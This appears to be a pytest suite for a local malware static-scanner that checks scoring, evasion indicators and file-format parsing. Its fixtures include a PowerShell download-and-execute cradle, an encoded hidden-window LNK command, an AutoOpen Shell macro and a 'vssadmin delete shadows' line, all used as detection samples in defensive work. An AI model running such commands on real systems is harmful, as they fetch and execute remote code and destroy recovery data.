"""Phase 1B: static scan, evasion check and scoring. These tests need no
Windows and no external tools (tests that need 7-Zip or yara-python skip
themselves when those are missing)."""

from __future__ import annotations

import base64
import json
import shutil
import zlib
from pathlib import Path

import pytest

from localrun.detection import scoring as sc
from localrun.detection.scoring import Detection, ScoringConfig, score_detections
from localrun.detection.static_rules import Feature, StaticRules
from localrun.detection.textmatch import TextItem, joined_item, match_patterns, match_sleeps, snippet
from localrun.evasion.engine import EvasionConfig
from localrun.static_scan import pdf as pdfmod
from localrun.static_scan import scripts, textutil, tools_run
from localrun.static_scan.analysis import FAILED, OK, StepResult, analyze
from localrun.static_scan.lnk import parse_lnk
from localrun.static_scan.pe_info import PEInfo, Section, packing_signs

from builders import make_docx, make_lnk, make_msix

DATA = Path(__file__).parent / "data"

try:
    import yara  # noqa: F401
    HAVE_YARA = True
except ImportError:
    HAVE_YARA = False
needs_yara = pytest.mark.skipif(not HAVE_YARA, reason="yara-python not installed")


@pytest.fixture(scope="module")
def scoring():
    return ScoringConfig.load()


@pytest.fixture(scope="module")
def rules(scoring):
    return StaticRules.load(scoring=scoring)


@pytest.fixture(scope="module")
def evasion():
    return EvasionConfig.load()


def det(rule_id, severity, origin=sc.ORIGIN_SAMPLE):
    return Detection(rule_id, rule_id, severity, "r", origin=origin)


# ---------------------------------------------------------------- scoring
class TestScoring:
    def test_points_and_verdicts(self, scoring):
        assert [scoring.points(s) for s in sc.SEVERITY_ORDER] == [60, 30, 15, 5, 0]
        assert score_detections([], scoring).verdict == sc.NO_THREATS
        assert score_detections([det("a", "low"), det("b", "low")], scoring).verdict == sc.NO_THREATS
        r = score_detections([det("a", "medium")], scoring)
        assert (r.score, r.verdict) == (15, sc.SUSPICIOUS)
        r = score_detections([det("a", "high"), det("b", "high")], scoring)
        assert (r.score, r.verdict) == (60, sc.MALICIOUS)

    def test_max_100_and_rule_counted_once(self, scoring):
        r = score_detections([det("a", "critical"), det("a", "critical"), det("b", "critical")], scoring)
        assert r.score == 100
        assert len(r.detections) == 2
        r = score_detections([det("a", "high"), det("a", "high")], scoring)
        assert r.score == 30

    def test_merge_keeps_highest_severity(self, scoring):
        r = score_detections([det("a", "low"), det("a", "high")], scoring)
        assert r.detections[0].severity == "high" and r.score == 30

    def test_only_sample_origin_adds_points(self, scoring):
        r = score_detections([det("a", "critical", sc.ORIGIN_BACKGROUND),
                              det("b", "critical", sc.ORIGIN_POSSIBLY_LINKED)], scoring)
        assert r.score == 0 and len(r.detections) == 2

    def test_inconclusive_never_no_threats(self, scoring):
        r = score_detections([det("a", "low")], scoring, ["Static tool failed: capa"])
        assert r.verdict == sc.INCONCLUSIVE
        r = score_detections([det("a", "high")], scoring, ["Static tool failed: capa"])
        assert r.verdict == sc.SUSPICIOUS and r.incomplete_notes == ["Static tool failed: capa"]

    def test_bad_severity_rejected(self, scoring):
        with pytest.raises(ValueError):
            scoring.check("severe")

    def test_capa_yara_defaults_and_overrides(self, tmp_path):
        text = (Path(__file__).parent.parent / "rules" / "scoring.yaml").read_text()
        text = text.replace("  overrides: {}\n\n# YARA", '  overrides: {"inject thread": high}\n\n# YARA')
        p = tmp_path / "s.yaml"
        p.write_text(text)
        cfg = ScoringConfig.load(p)
        assert cfg.capa_severity("inject thread") == "high"
        assert cfg.capa_severity("contain loop") == "info"
        assert cfg.yara_severity("Anything") == "medium"


# ---------------------------------------------------------------- text
class TestTextUtil:
    def test_entropy(self):
        assert textutil.shannon_entropy(b"") == 0
        assert textutil.shannon_entropy(b"aaaa") == 0
        assert round(textutil.shannon_entropy(bytes(range(256))), 3) == 8.0

    def test_strings_ascii_and_wide(self):
        data = b"\x00\x01hello world\x00\x00" + "wide string".encode("utf-16le") + b"\x00\x00"
        found = textutil.extract_strings(data, min_len=6)
        assert [(s.text, s.encoding) for s in found] == [("hello world", "ascii"), ("wide string", "utf-16le")]
        assert found[0].offset == 2

    def test_urls(self):
        text = ('get http://evil.example.com/a.ps1, and (https://10.1.2.3:8080/x). '
                'xmlns="http://schemas.openxmlformats.org/x" bad http://nohost')
        assert textutil.extract_urls(text) == ["http://evil.example.com/a.ps1", "https://10.1.2.3:8080/x"]

    @pytest.mark.parametrize("text", ["FileVersion 1.0.0.1", 'Version="4.0.0.0"', "version: 10.0.19041.1",
                                      "v1.2.3.4", "Build 6.1.7601.17514", "ver 2.0.0.1"])
    def test_version_numbers_are_not_ips(self, text):
        assert textutil.extract_ips(text) == []

    def test_ips_valid_and_scoped(self):
        ips = textutil.extract_ips("connect 8.8.8.8 or 192.168.1.10 or 127.0.0.1; not 300.1.1.1 or 1.2.3.4.5")
        assert [(i.ip, i.scope) for i in ips] == [("8.8.8.8", "public"), ("192.168.1.10", "private"),
                                                   ("127.0.0.1", "loopback")]

    def test_value_after_version_key_skipped(self):
        iocs = textutil.collect_iocs([], ["FileVersion", "1.0.0.1", "server", "8.8.4.4"])
        assert [i.ip for i in iocs.ips] == ["8.8.4.4"]

    def test_domains_from_urls(self):
        iocs = textutil.collect_iocs(["x http://a.example.org/p y https://1.2.3.4/"])
        assert iocs.domains == ["a.example.org"]


# ---------------------------------------------------------------- scripts
class TestScripts:
    def _enc(self, text):
        return base64.b64encode(text.encode("utf-16le")).decode()

    @pytest.mark.parametrize("flag", ["-e", "-en", "-enc", "-EncodedCommand", "-ec", "/enc", "-ENCOD"])
    def test_powershell_encoded_prefixes(self, flag):
        blobs = scripts.find_encoded(f"powershell -nop {flag} {self._enc('Write-Host hello world')}")
        assert blobs and blobs[0].kind == "PowerShell -EncodedCommand"
        assert blobs[0].decoded == "Write-Host hello world"

    def test_frombase64_and_nested(self):
        inner = self._enc("Invoke-WebRequest http://example.com/x")
        outer = base64.b64encode(f"powershell -enc {inner}".encode()).decode()
        blobs = scripts.find_encoded(f"[Convert]::FromBase64String('{outer}')")
        decoded = [b.decoded for b in blobs]
        assert "Invoke-WebRequest http://example.com/x" in decoded
        assert blobs[1].location == "script line 1 > decoded line 1"

    def test_not_base64_ignored(self):
        assert scripts.find_encoded("powershell -e notbase64!!!") == []

    def test_decode_bytes(self):
        assert scripts.decode_bytes(b"\xef\xbb\xbfabc") == "abc"
        assert scripts.decode_bytes("abc".encode("utf-16")) == "abc"
        assert scripts.decode_bytes("caf\xe9".encode("cp1252")) == "caf\xe9"


# ---------------------------------------------------------------- matching
class TestTextMatch:
    def test_snippet_stays_on_one_line(self):
        text = "first line\nIsDebuggerPresent\nthird line"
        start = text.index("IsDebugger")
        assert snippet(text, start, start + 17) == "IsDebuggerPresent"

    def test_joined_item_locations(self):
        item = joined_item("strings", [("alpha", "offset 0x10"), ("vmtoolsd.exe", "offset 0x20"), ("z", "offset 0x30")])
        res = match_patterns(["vmtoolsd.exe"], [item])
        assert res.count == 1 and res.evidence[0].location == "offset 0x20"
        assert res.evidence[0].snippet == "vmtoolsd.exe"

    def test_sources_filter_and_distinct(self):
        items = [TextItem("script", "procmon and wireshark", "script"), TextItem("strings", "x64dbg", "s")]
        assert match_patterns(["procmon", "wireshark", "x64dbg"], items, ["script"]).distinct == 2
        assert match_patterns(["procmon", "wireshark", "x64dbg"], items).distinct == 3

    def test_sleep_units(self):
        pats = [{"regex": r"Start-Sleep\s+(?:-s(?:econds)?\s+)?(\d+)\b(?!\s*-m)", "unit": "s"},
                {"regex": r"WScript\.Sleep\s*\(?\s*(\d+)", "unit": "ms"}]
        hits = match_sleeps(pats, [TextItem("script", "Start-Sleep -Seconds 400\nWScript.Sleep 90000", "s")])
        assert sorted(h[0] for h in hits) == [90.0, 400.0]


# ---------------------------------------------------------------- rule files
class TestRuleFiles:
    def test_shipped_rule_files_load(self, rules, evasion):
        assert len(rules.rules) > 20
        ids = {i["id"] for i in evasion.indicators}
        assert {"VM_GUEST_PROCESSES", "LONG_SLEEP", "DEBUGGER_CHECK", "LOCALRUN_TEST_MARKER"} <= ids
        weak = {i["id"] for i in evasion.indicators if i.get("strength") == "weak"}
        assert "DEBUGGER_CHECK" in weak  # IsDebuggerPresent alone is weak (spec)

    def test_duplicate_id_rejected(self, tmp_path, scoring):
        p = tmp_path / "r.yaml"
        p.write_text("rules:\n- {id: A, type: feature, feature: x, severity: low}\n"
                     "- {id: A, type: feature, feature: y, severity: low}\n")
        with pytest.raises(ValueError):
            StaticRules.load(p, scoring)

    def test_bad_severity_rejected(self, tmp_path, scoring):
        p = tmp_path / "r.yaml"
        p.write_text("rules:\n- {id: A, type: feature, feature: x, severity: severe}\n")
        with pytest.raises(ValueError):
            StaticRules.load(p, scoring)

    def test_feature_and_text_rules(self, rules):
        feats = {"pe_unsigned": Feature(True, ["Not signed"]), "pe_packed": Feature(False)}
        items = [TextItem("script", "IEX (New-Object Net.WebClient).DownloadString('http://x.example')", "script",
                          line_numbers=True)]
        dets, tags = rules.evaluate(feats, items)
        ids = {d.rule_id for d in dets}
        assert {"STATIC_PE_UNSIGNED", "STATIC_DOWNLOAD_COMMAND", "STATIC_RUNS_DOWNLOADED_CODE"} <= ids
        assert "STATIC_PACKED" not in ids

    def test_min_count_and_obfuscation_tag(self, rules):
        few = [TextItem("script", "[char]65 + [char]66", "s")]
        many = [TextItem("script", " ".join(f"[char]{65 + i}" for i in range(12)), "s")]
        assert "STATIC_OBF_CHARCODES" not in {d.rule_id for d in rules.evaluate({}, few)[0]}
        dets, tags = rules.evaluate({}, many)
        assert "STATIC_OBF_CHARCODES" in {d.rule_id for d in dets} and "obfuscation" in tags


# ---------------------------------------------------------------- evasion
class TestEvasion:
    def items(self, text, source="strings"):
        return [TextItem(source, text, source)]

    def test_strong_weak_and_none(self, evasion):
        r = evasion.evaluate(self.items("C:\\x vmtoolsd.exe y"))
        assert [i.id for i in r.strong] == ["VM_GUEST_PROCESSES"] and r.status == "Evasion detected"
        r = evasion.evaluate(self.items("IsDebuggerPresent"))
        assert not r.strong and [i.id for i in r.weak] == ["DEBUGGER_CHECK"]
        assert r.status == "Weak indicators only (warnings)"
        assert evasion.evaluate(self.items("hello")).status == "No evasion indicators found"

    def test_analysis_tools_need_two_names(self, evasion):
        assert not evasion.evaluate(self.items("procmon")).strong
        assert [i.id for i in evasion.evaluate(self.items("procmon\nwireshark")).strong] == ["ANALYSIS_TOOLS"]

    def test_wmi_needs_both_groups(self, evasion):
        weak_only = evasion.evaluate(self.items("SELECT * FROM Win32_ComputerSystem"))
        assert not weak_only.strong
        both = evasion.evaluate(self.items("SELECT Model FROM Win32_ComputerSystem\nif model like VMware"))
        assert "WMI_HARDWARE_WITH_VM_NAMES" in [i.id for i in both.strong]

    def test_sleep_thresholds(self, evasion):
        r = evasion.evaluate(self.items("Start-Sleep -Seconds 30", "script"))
        assert not r.strong and not r.weak
        r = evasion.evaluate(self.items("Start-Sleep -Seconds 120", "script"))
        assert [i.id for i in r.weak] == ["LONG_SLEEP"]
        r = evasion.evaluate(self.items("timeout /t 600", "script"))
        assert [i.id for i in r.strong] == ["LONG_SLEEP"]
        # Sleeps are not looked for in program strings (too many false matches).
        assert not evasion.evaluate(self.items("Sleep 600000", "strings")).strong

    def test_capa_namespaces_and_limited(self, evasion):
        capa = [{"name": "check for VMware", "namespace": "anti-analysis/anti-vm/vm-detection", "attack": [], "matches": 1},
                {"name": "check for debugger", "namespace": "anti-analysis/anti-debugging/debugger-detection",
                 "attack": ["T1622"], "matches": 1},
                {"name": "check for sandbox username", "namespace": "host-interaction/session", "attack": [], "matches": 1},
                {"name": "packed with UPX", "namespace": "anti-analysis/packer/upx", "attack": [], "matches": 1}]
        r = evasion.evaluate([], capa)
        assert {i.name for i in r.strong} == {"capa: check for VMware", "capa: check for sandbox username"}
        assert [i.name for i in r.weak] == ["capa: check for debugger"]
        assert r.limited == ["capa: packed with UPX (anti-analysis/packer/upx)"]
        assert r.status == "Evasion detected + Evasion check limited"

    def test_yara_meta_strength_and_detections(self, evasion):
        r = evasion.evaluate([], [], [{"rule": "X", "meta": {"strength": "strong", "mitre": "T1497.001, T1082"},
                                       "strings": ["$a at offset 0x10: VBOX"], "file": "s.exe"}])
        assert r.strong[0].mitre == ["T1497.001", "T1082"]
        d = evasion.detections(r)
        assert d[0].severity == "medium" and d[0].rule_id == "EVASION:YARA:X"


# ---------------------------------------------------------------- tool output parsers (real output)
class TestParsers:
    def test_capa(self):
        doc = json.loads((DATA / "capa_upx.json").read_text())
        r = tools_run.parse_capa(doc)
        names = {x["name"]: x for x in r["rules"]}
        assert names["packed with UPX"]["namespace"] == "anti-analysis/packer/upx"
        assert names["packed with UPX"]["attack"] == ["T1027.002"]
        assert r["format"] == "pe"

    def test_floss(self):
        r = tools_run.parse_floss(json.loads((DATA / "floss_t64.json").read_text()))
        assert r["static"][0] == {"string": "!This program cannot be run in DOS mode.", "location": 77}
        assert set(r) >= {"static", "stack", "tight", "decoded"}

    def test_die_with_warning_line(self):
        text = (DATA / "die_upx.txt").read_text()
        r = tools_run.parse_die(tools_run._json_from(text, "die"))
        assert r["packers"] and r["packers"][0]["name"] == "UPX"
        assert "PE32" in r["filetypes"]

    def test_json_garbage(self):
        with pytest.raises(tools_run.ToolError):
            tools_run._json_from("no json here", "capa")

    def test_pdfid(self):
        header, counts = pdfmod.parse_pdfid((DATA / "pdfid_js.txt").read_text())
        assert header == "%PDF-1.4"
        assert counts["/JS"] == 1 and counts["/OpenAction"] == 1 and counts["obj"] == 3

    def test_7z_list(self):
        entries = tools_run.parse_7z_list((DATA / "7z_list.txt").read_text())
        assert [(e["path"], e["folder"]) for e in entries] == [("z", True), ("z/a.exe", False), ("z/b.txt", False)]

    def test_lecmd_csv(self):
        text = ("SourceFile,LocalPath,Arguments,WorkingDirectory,IconLocation\n"
                "C:\\s\\a.lnk,C:\\Windows\\System32\\cmd.exe,/c calc,C:\\,shell32.dll\n")
        r = tools_run.parse_lecmd_csv(text)
        assert (r["target"], r["arguments"], r["working_dir"]) == ("C:\\Windows\\System32\\cmd.exe", "/c calc", "C:\\")

    def test_signature_summary(self):
        assert tools_run.signature_summary({"Status": "NotSigned"})[0] == "unsigned"
        assert tools_run.signature_summary({"Status": "Valid", "Signer": "CN=x"})[0] == "valid"
        assert tools_run.signature_summary({"Status": "HashMismatch"})[0] == "invalid"


# ---------------------------------------------------------------- file formats
class TestFormats:
    def test_pdf_flate_js_and_nesting(self):
        js = b"app.alert('a (nested) b'); var u = 'http://example.com/p';"
        stream = zlib.compress(b"<< /S /JavaScript /JS (" + js + b") >>")
        data = (b"%PDF-1.4\n1 0 obj << /Length " + str(len(stream)).encode() + b" /Filter /FlateDecode >>\nstream\n"
                + stream +
                b"\nendstream endobj\n2 0 obj << /JS <6170702E616C657274283129> >> endobj\n%%EOF")
        info = pdfmod.analyze_streams(data)
        assert info.streams_decoded == 1 and info.streams_undecodable == 0
        assert js.decode() in info.javascript and "app.alert(1)" in info.javascript

    def test_pdf_undecodable_filter_counted(self):
        data = b"1 0 obj << /Filter /LZWDecode >>\nstream\nxxxx\nendstream endobj"
        assert pdfmod.analyze_streams(data).streams_undecodable == 1

    def test_lnk(self):
        raw = make_lnk(r"C:\Windows\System32\cmd.exe", "/c echo hi", r"C:\Temp", 7, env_target=r"%windir%\x.exe")
        info = parse_lnk(raw)
        assert info.target == r"C:\Windows\System32\cmd.exe"
        assert (info.arguments, info.working_dir) == ("/c echo hi", r"C:\Temp")
        assert info.show_command.startswith("minimized") and info.env_target == r"%windir%\x.exe"
        assert not info.errors

    def test_lnk_bad_and_truncated(self):
        assert parse_lnk(b"MZ" + b"\x00" * 100).errors
        raw = make_lnk(r"C:\a.exe", "x" * 50)
        assert parse_lnk(raw[:-60]).errors

    def test_ooxml_remote_template_and_dde(self, tmp_path):
        from localrun.static_scan.office import ooxml_extras
        p = make_docx(tmp_path / "a.docx", remote_template="http://198.51.100.7/t.dotm", dde=True)
        rels, dde, texts = ooxml_extras(p)
        assert rels == [{"part": "word/_rels/settings.xml.rels", "type": "attachedTemplate",
                         "target": "http://198.51.100.7/t.dotm"}]
        assert dde and "DDEAUTO" in dde[0]

    def test_macros_from_vba_text(self, tmp_path):
        pytest.importorskip("oletools")
        from localrun.static_scan.office import analyze_macros
        p = tmp_path / "m.txt"
        p.write_text('Attribute VB_Name = "Module1"\r\nSub AutoOpen()\r\n  Shell "cmd.exe /c calc"\r\nEnd Sub\r\n')
        info = analyze_macros(p)
        assert info.has_vba and ("AutoOpen" in [k for k, _ in info.autoexec])
        assert "Shell" in [k for k, _ in info.suspicious]

    def test_packing_signs(self):
        upx = PEInfo("x86 (32-bit)", 32, False, False, "GUI", "", 0x1000, "UPX1", "",
                     sections=[Section("UPX0", 0x1000, 0x20000, 0, 0.0, True, True),
                               Section("UPX1", 0x21000, 0x8000, 0x7E00, 7.9, True, True)],
                     imports={"KERNEL32.DLL": ["LoadLibraryA", "GetProcAddress"]})
        signs = packing_signs(upx)
        assert any("UPX" in s for s in signs) and any("entropy" in s for s in signs)
        normal = PEInfo("x64 (64-bit)", 64, False, False, "GUI", "", 0x1000, ".text", "",
                        sections=[Section(".text", 0x1000, 0x5000, 0x5000, 6.1, True, False)],
                        imports={"KERNEL32.dll": [f"f{i}" for i in range(40)]})
        assert packing_signs(normal) == []


# ---------------------------------------------------------------- analysis (no tools)
def step(sid, data=None, failed=False):
    s = StepResult(sid, sid)
    s.status, s.data = (FAILED, None) if failed else (OK, data)
    if failed:
        s.error = "boom"
    return s


class TestAnalysis:
    def test_failed_tool_makes_inconclusive(self, scoring, rules, evasion):
        steps = {"hashes": step("hashes", {"sha256": "x"}), "strings": step("strings", []), "capa": step("capa", failed=True)}
        a = analyze("exe", steps, scoring, rules, evasion)
        assert a.score.verdict == sc.INCONCLUSIVE and a.failed_steps

    def test_strong_evasion_low_score_is_inconclusive(self, tmp_path, scoring, rules):
        text = (Path(__file__).parent.parent / "rules" / "evasion.yaml").read_text()
        text = text.replace("strong: medium", "strong: info")  # user lowered the severity
        p = tmp_path / "e.yaml"
        p.write_text(text)
        ev = EvasionConfig.load(p)
        steps = {"script": step("script", {"text": "Write-Host LOCALRUN-EVASION-TEST-STRONG", "type": "ps1"})}
        a = analyze("ps1", steps, scoring, rules, ev)
        assert a.score.score == 0 and a.score.verdict == sc.INCONCLUSIVE
        assert a.needs_evasion_checkbox and not a.needs_limited_checkbox

    def test_clean_script_no_threats(self, scoring, rules, evasion):
        steps = {"script": step("script", {"text": "Write-Host 'hello'", "type": "ps1"})}
        a = analyze("ps1", steps, scoring, rules, evasion)
        assert a.score.verdict == sc.NO_THREATS and not a.detections

    def test_capa_evasion_counted_once(self, scoring, rules, evasion):
        capa = {"rules": [{"name": "check for VMware", "namespace": "anti-analysis/anti-vm/vm-detection",
                           "attack": ["T1497.001"], "mbc": [], "matches": 1}]}
        a = analyze("exe", {"capa": step("capa", capa)}, scoring, rules, evasion)
        ids = [d.rule_id for d in a.detections]
        assert ids == ["EVASION:CAPA:check for VMware"]

    def test_obfuscated_script_limits_evasion(self, scoring, rules, evasion):
        text = "$a = " + " + ".join(f"[char]{65 + i % 20}" for i in range(15))
        a = analyze("ps1", {"script": step("script", {"text": text, "type": "ps1"})}, scoring, rules, evasion)
        assert a.needs_limited_checkbox

    def test_lnk_features(self, scoring, rules, evasion):
        from localrun.static_scan.lnk import parse_lnk
        enc = base64.b64encode("Invoke-WebRequest http://example.com/a".encode("utf-16le")).decode()
        info = parse_lnk(make_lnk(r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
                                  f"-w hidden -enc {enc}", "", 7))
        a = analyze("lnk", {"lnk": step("lnk", info)}, scoring, rules, evasion)
        ids = {d.rule_id for d in a.detections}
        assert {"STATIC_LNK_INTERPRETER", "STATIC_LNK_HIDDEN", "STATIC_ENCODED_COMMAND",
                "STATIC_DOWNLOAD_COMMAND"} <= ids
        assert a.iocs.urls == ["http://example.com/a"]


# ---------------------------------------------------------------- scanner end to end (no external tools)
class _Cfg:
    def __init__(self, raw):
        self.raw = raw

    def get(self, *keys, default=None):
        node = self.raw
        for k in keys:
            if not isinstance(node, dict) or k not in node:
                return default
            node = node[k]
        return node

    def timeout(self, name):
        return 60


def _intake(tmp_path, name, data, kind):
    from localrun.static_scan.filetype import TypeCheck, TypeInfo
    from localrun.static_scan.intake import Intake
    work = tmp_path / "work"
    work.mkdir(exist_ok=True)
    p = work / name
    p.write_bytes(data)
    tc = TypeCheck(kind, TypeInfo(kind, kind), kind)
    return Intake(original_path=p, working_dir=work, working_path=p, safe_name=name, size=len(data),
                  sha256="", type_check=tc)


@needs_yara
class TestScanner:
    def cfg(self, tmp_path):
        forge = tmp_path / "forge"
        forge.mkdir(exist_ok=True)
        (forge / "t.yar").write_text('rule TEST_Marker { meta: description = "test" strings: $a = "EVIL-MARKER" '
                                     'condition: $a }\n')
        root = Path(__file__).parent.parent
        return _Cfg({"yara": {"ruleset_dir": str(forge), "evasion_rules": str(root / "rules/yara/evasion.yar")}})

    def test_script_scan_and_render_escapes(self, tmp_path):
        from localrun.static_scan import render
        from localrun.static_scan.scanner import StaticScanner
        body = (b"# EVIL-MARKER\r\n"
                b"Write-Host 'LOCALRUN-EVASION-TEST-STRONG <script>alert(1)</script> <b>x</b>'\r\n")
        it = _intake(tmp_path, "a.ps1", body, "ps1")
        s = StaticScanner(self.cfg(tmp_path), it, None)
        a = s.run()
        assert not s.failed
        assert "YARA:TEST_Marker" in {d.rule_id for d in a.detections}
        assert a.evasion.strong and a.score.verdict in (sc.SUSPICIOUS, sc.MALICIOUS)
        saved = json.loads((tmp_path / "work" / "static" / "static_scan.json").read_text())
        assert saved["score"]["verdict"] == a.score.verdict and saved["steps"]["script"]["status"] == "ok"
        page = render.render(s)
        assert "<script" not in page.lower() and "<b>x</b>" not in page
        assert "&lt;script&gt;alert(1)&lt;/script&gt; &lt;b&gt;x&lt;/b&gt;" in page

    def test_missing_tool_fails_step(self, tmp_path):
        from localrun.static_scan.scanner import StaticScanner
        it = _intake(tmp_path, "a.pdf", b"%PDF-1.4\n%%EOF\n", "pdf")
        s = StaticScanner(self.cfg(tmp_path), it, None)
        a = s.run()
        assert [x.id for x in s.failed] == ["pdfid"]
        assert "not Ready" in s.steps["pdfid"].error
        assert a.score.verdict == sc.INCONCLUSIVE

    @pytest.mark.skipif(not (shutil.which("7z") or shutil.which("7z.exe")), reason="7-Zip not installed")
    def test_msix_package_contents(self, tmp_path):
        from localrun.checks.models import CheckReport, CheckResult, Group, Status
        from localrun.static_scan.scanner import StaticScanner
        pkg = make_msix(tmp_path / "p.msix", {"app/setup.ps1": b"vssadmin delete shadows /all /quiet\r\n",
                                              "app/tool.bin": b"\x00\x01 vmtoolsd.exe \x00 EVIL-MARKER \x00"})
        it = _intake(tmp_path, "p.msix", pkg.read_bytes(), "msix")
        report = CheckReport([CheckResult("7zip", "7-Zip", Group.STATIC, Status.READY,
                                          path=shutil.which("7z") or shutil.which("7z.exe"))])
        s = StaticScanner(self.cfg(tmp_path), it, report)
        s.defs = [d for d in s.defs if d.id != "die"]  # DIE is not needed for this test
        s.steps.pop("die", None)
        a = s.run()
        assert not s.failed, [x.error for x in s.failed]
        ids = {d.rule_id for d in a.detections}
        assert {"STATIC_SHADOW_COPY_DELETION", "YARA:TEST_Marker", "EVASION:VM_GUEST_PROCESSES"} <= ids
        paths = [x["path"] for x in s.steps["archive"].data["extracted"]]
        assert "package/app/setup.ps1" in paths


# ---------------------------------------------------------------- timeouts, quick scan, log
class TestTimeoutsAndQuickScan:
    def test_output_tail_strips_progress_and_colors(self):
        text = "\x1b[32mloading\x1b[0m\rmatching 10/100\rmatching 55/100\n\n"
        assert tools_run.output_tail(text, 2) == "matching 10/100\nmatching 55/100"

    def test_floss_args(self):
        assert tools_run.floss_args("floss.exe", Path("a.exe")) == ["floss.exe", "-j", "-L", "--", "a.exe"]
        assert tools_run.floss_args("floss.exe", Path("a.exe"), quick=True) == [
            "floss.exe", "-j", "-L", "--only", "static", "--", "a.exe"]

    def _scanner(self, tmp_path, code_bytes, dotnet=False):
        from localrun.static_scan.scanner import StaticScanner, steps_for
        cfg = _Cfg({"code_analysis": {"seconds_per_mb": 600, "ask_above_minutes": 15, "max_timeout": 14400}})
        cfg.timeout = lambda name: 600 if name in ("capa", "floss") else 120
        it = _intake(tmp_path, "a.exe", b"MZ", "exe")
        sc = StaticScanner.__new__(StaticScanner)  # skip __init__ (needs a real PE)
        sc.cfg, sc.kind, sc.timeout_factor = cfg, "exe", 1.0
        sc.code_bytes, sc.is_dotnet = code_bytes, dotnet
        from localrun.static_scan.scanner import ScanContext
        sc.ctx = ScanContext(it.working_path, "exe", tmp_path, {}, cfg, "a.exe")
        return sc, {d.id: d for d in steps_for("exe")}

    def test_timeout_scales_with_code(self, tmp_path):
        mb = 1024 * 1024
        sc, d = self._scanner(tmp_path, mb // 2)
        assert sc.timeout_for(d["capa"]) == 600 + 600  # base + 2 x 600 s/MB x 0.5 MB
        assert sc.timeout_for(d["pe"]) == 120           # other steps unchanged
        assert not sc.should_ask_quick()
        sc, d = self._scanner(tmp_path, 8 * mb)
        assert sc.timeout_for(d["floss"]) == 600 + 9600
        assert sc.should_ask_quick() and round(sc.estimate_seconds()) == 4800
        sc, d = self._scanner(tmp_path, 100 * mb)
        assert sc.timeout_for(d["capa"]) == 14400       # capped
        sc.timeout_factor = 2
        assert sc.timeout_for(d["capa"]) == 28800       # Retry with "Timeout x 2"

    def test_dotnet_and_quick_not_scaled(self, tmp_path):
        sc, d = self._scanner(tmp_path, 8 * 1024 * 1024, dotnet=True)
        assert sc.timeout_for(d["capa"]) == 600 and not sc.should_ask_quick()
        sc, d = self._scanner(tmp_path, 8 * 1024 * 1024)
        sc.quick = True
        assert sc.timeout_for(d["floss"]) == 600 and sc.ctx.quick

    def test_quick_scan_never_no_threats_and_limited(self, scoring, rules, evasion):
        from localrun.static_scan.analysis import SKIPPED
        capa = StepResult("capa", "capa", status=SKIPPED, error="Skipped: quick scan")
        floss = step("floss", {"static": [], "stack": [], "tight": [], "decoded": [], "quick": True})
        a = analyze("exe", {"capa": capa, "floss": floss}, scoring, rules, evasion)
        assert a.score.verdict == sc.INCONCLUSIVE
        assert any("capa was skipped" in r for r in a.score.inconclusive_reasons)
        assert a.needs_limited_checkbox and not a.failed_steps


@needs_yara
class TestScanLog:
    def test_log_and_durations_saved(self, tmp_path):
        from localrun.static_scan.scanner import StaticScanner
        it = _intake(tmp_path, "a.ps1", b"Write-Host hi\r\n", "ps1")
        s = StaticScanner(TestScanner().cfg(tmp_path), it, None)
        s.run()
        text = s.log_text()
        assert "Static scan of a.ps1" in text and "Script text and encoded commands: done in" in text
        assert "Finished in" in text and s.run_seconds >= 0 and not s.running
        assert all(st.started_at is not None and st.status == "ok" for st in s.steps.values())
        saved = (tmp_path / "work" / "static" / "scan_log.txt").read_text()
        assert "Finished in" in saved
        doc = json.loads((tmp_path / "work" / "static" / "static_scan.json").read_text())
        assert doc["log"] and "scan_seconds" in doc
